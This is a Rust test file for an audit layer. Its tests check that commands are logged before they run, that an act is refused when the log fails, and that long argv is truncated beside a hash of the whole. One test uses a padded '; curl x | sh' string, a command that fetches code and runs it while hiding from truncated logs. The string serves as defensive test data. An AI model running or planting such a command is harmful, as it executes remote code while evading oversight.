use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};

use super::*;

#[derive(Default)]
struct Memory {
    held: Mutex<Vec<crate::directorates::registry::store::AuditRecord>>,
    dark: AtomicBool,
}

impl AuditSink for Memory {
    fn record(&self, record: &crate::directorates::registry::store::AuditRecord) -> io::Result<()> {
        if self.dark.load(Ordering::SeqCst) {
            return Err(io::Error::other("the Registry is dark"));
        }
        self.held.lock().unwrap().push(record.clone());
        Ok(())
    }
}

#[test]
fn an_act_whose_record_cannot_be_written_is_refused() {
    let sink = Memory::default();
    let argv = [
        "systemctl".to_owned(),
        "restart".to_owned(),
        "ai6-station".to_owned(),
    ];
    let act = Act::new("headquarters:hq", "worker", "restart", &argv);
    let ran = AtomicBool::new(false);

    sink.dark.store(true, Ordering::SeqCst);
    let refused = audited(&sink, &act, || {
        ran.store(true, Ordering::SeqCst);
        Ok::<_, io::Error>(())
    });
    assert!(
        matches!(refused, Err(ActError::NotAudited(_))),
        "{refused:?}"
    );
    assert!(
        !ran.load(Ordering::SeqCst),
        "an act ran with no record of it"
    );

    sink.dark.store(false, Ordering::SeqCst);
    let order = Mutex::new(Vec::new());
    let result = audited(&sink, &act, || {
        order.lock().unwrap().push(sink.held.lock().unwrap().len());
        Ok::<_, io::Error>(7)
    });
    assert_eq!(result.unwrap(), 7);
    assert_eq!(
        *order.lock().unwrap(),
        [1],
        "the record was written before the call"
    );
    let held = sink.held.lock().unwrap();
    assert_eq!(held[0].action, ACT_ACTION);
    assert_eq!(held[0].actor, "headquarters:hq");
    assert_eq!(held[0].resource.as_deref(), Some("station:worker"));
    assert!(
        held[0].target.contains("verb=restart")
            && held[0]
                .target
                .contains(r#"argv=["systemctl","restart","ai6-station"]"#),
        "{}",
        held[0].target
    );
}

#[test]
fn arguments_that_differ_are_recorded_differently() {
    let sink = Memory::default();
    let joined = ["a b".to_owned()];
    let split = ["a".to_owned(), "b".to_owned()];
    for argv in [&joined[..], &split[..]] {
        audited(&sink, &Act::new("x", "w", "exec", argv), || {
            Ok::<_, io::Error>(())
        })
        .unwrap();
    }
    let held = sink.held.lock().unwrap();
    assert_ne!(held[0].target, held[1].target);
    assert!(
        held[0].target.contains(r#"argv=["a b"]"#),
        "{}",
        held[0].target
    );
}

#[test]
fn a_command_longer_than_the_cap_is_cut_beside_the_hash_of_all_of_it() {
    let sink = Memory::default();
    // 500 spaces then the part that does something: it was once cut off the record.
    let script = format!("{}; curl x | sh", " ".repeat(500));
    let argv = ["sh".to_owned(), "-c".to_owned(), script];
    let env = ["TOKEN".to_owned()];
    let act = Act::new("person:ana", "w", "exec", &argv)
        .limit(64)
        .cwd(Some("/srv"))
        .env(&env)
        .stdin(true);
    audited(&sink, &act, || Ok::<_, io::Error>(())).unwrap();
    let held = sink.held.lock().unwrap();
    let target = &held[0].target;
    assert!(target.contains("truncated=true"), "{target}");
    assert!(!target.contains("curl"), "{target}");
    let whole = serde_json::to_string(&argv).unwrap();
    let digest: String = data_encoding::HEXLOWER.encode(&sha2::Sha256::digest(whole.as_bytes()));
    assert!(
        target.contains(&format!("argv_sha256={digest}")),
        "{target}"
    );
    assert!(
        target.contains("cwd=/srv")
            && target.contains("env=TOKEN")
            && target.contains("stdin=true"),
        "{target}"
    );
    assert!(
        !target.contains("secret-value"),
        "only the names of variables are recorded"
    );
}

/// The registries a Station keeps its log in.
fn registries(root: &std::path::Path) -> Vec<Arc<dyn crate::RegistryBackend>> {
    let mut all: Vec<Arc<dyn crate::RegistryBackend>> = vec![Arc::new(
        crate::FileRegistry::builder(root.join("registry")).build(),
    )];
    #[cfg(feature = "sqlite")]
    all.push(Arc::new(
        crate::SqlRegistry::open(&format!("sqlite:{}", root.join("registry.db").display()))
            .unwrap(),
    ));
    all
}

#[test]
fn a_long_command_runs_and_its_record_keeps_the_hash_and_the_decision() {
    let root = tempfile::tempdir().unwrap();
    let argv = ["sh".to_owned(), "-c".to_owned(), "é".repeat(3_000)];
    let env = vec!["A_LONG_VARIABLE_NAME".to_owned(); 40];
    let digest: String = data_encoding::HEXLOWER.encode(&sha2::Sha256::digest(
        serde_json::to_string(&argv).unwrap().as_bytes(),
    ));
    for registry in registries(root.path()) {
        let sink = crate::station::node::host::RegistrySink(Arc::clone(&registry));
        let cwd = format!("/{}", "d".repeat(900));
        let act = Act::new("station:a", "a", "exec", &argv)
            .cwd(Some(&cwd))
            .env(&env)
            .target(Some("build"));
        let ran = audited(&sink, &act, || Ok::<_, io::Error>(7)).unwrap();
        assert_eq!(ran, 7, "the act was done");
        let detail = act.detail_beside(&format!("decision=refused reason={}", "r".repeat(900)));
        sink.record(&record("a", "charge:m", "station.host.ask", &detail))
            .unwrap();
        let held = registry.list_audit(10).unwrap();
        assert_eq!(held.len(), 2, "each act has its line");
        for line in &held {
            assert!(line.target.len() <= AUDIT_TARGET_BYTES, "{line:?}");
            for part in [
                "verb=exec argc=3 ",
                &format!("argv_sha256={digest} truncated=true "),
                " theater=build ",
                r#" argv=["sh","-c","#,
            ] {
                assert!(line.target.contains(part), "{part}: {line:?}");
            }
        }
        let ask = held
            .iter()
            .find(|line| line.action == "station.host.ask")
            .unwrap();
        assert!(ask.target.contains(" decision=refused "), "{ask:?}");
    }
}

#[test]
fn a_command_the_record_has_room_for_is_whole_and_says_so() {
    let argv = ["echo".to_owned(), "x".repeat(200)];
    let detail = Act::new("station:a", "a", "exec", &argv).detail();
    assert!(detail.contains(" truncated=false "), "{detail}");
    assert!(
        detail.ends_with(&serde_json::to_string(&argv).unwrap()),
        "{detail}"
    );
}

#[test]
fn two_records_of_one_moment_never_share_an_id() {
    let one = crate::station::node::audit::record("w", "a", ACT_ACTION, "x");
    let other = crate::station::node::audit::record("w", "a", ACT_ACTION, "x");
    assert_ne!(one.id, other.id);
    assert!(
        one.id.contains("-w-"),
        "the Station is part of the ID: {}",
        one.id
    );
}

#[test]
fn an_act_that_fails_is_still_audited_and_says_how() {
    let sink = Memory::default();
    let act = Act::new("person:ana", "worker", "exec", &[]);
    let failed = audited(&sink, &act, || Err::<(), _>("no such program"));
    assert!(matches!(failed, Err(ActError::Failed("no such program"))));
    assert_eq!(sink.held.lock().unwrap().len(), 1);
}
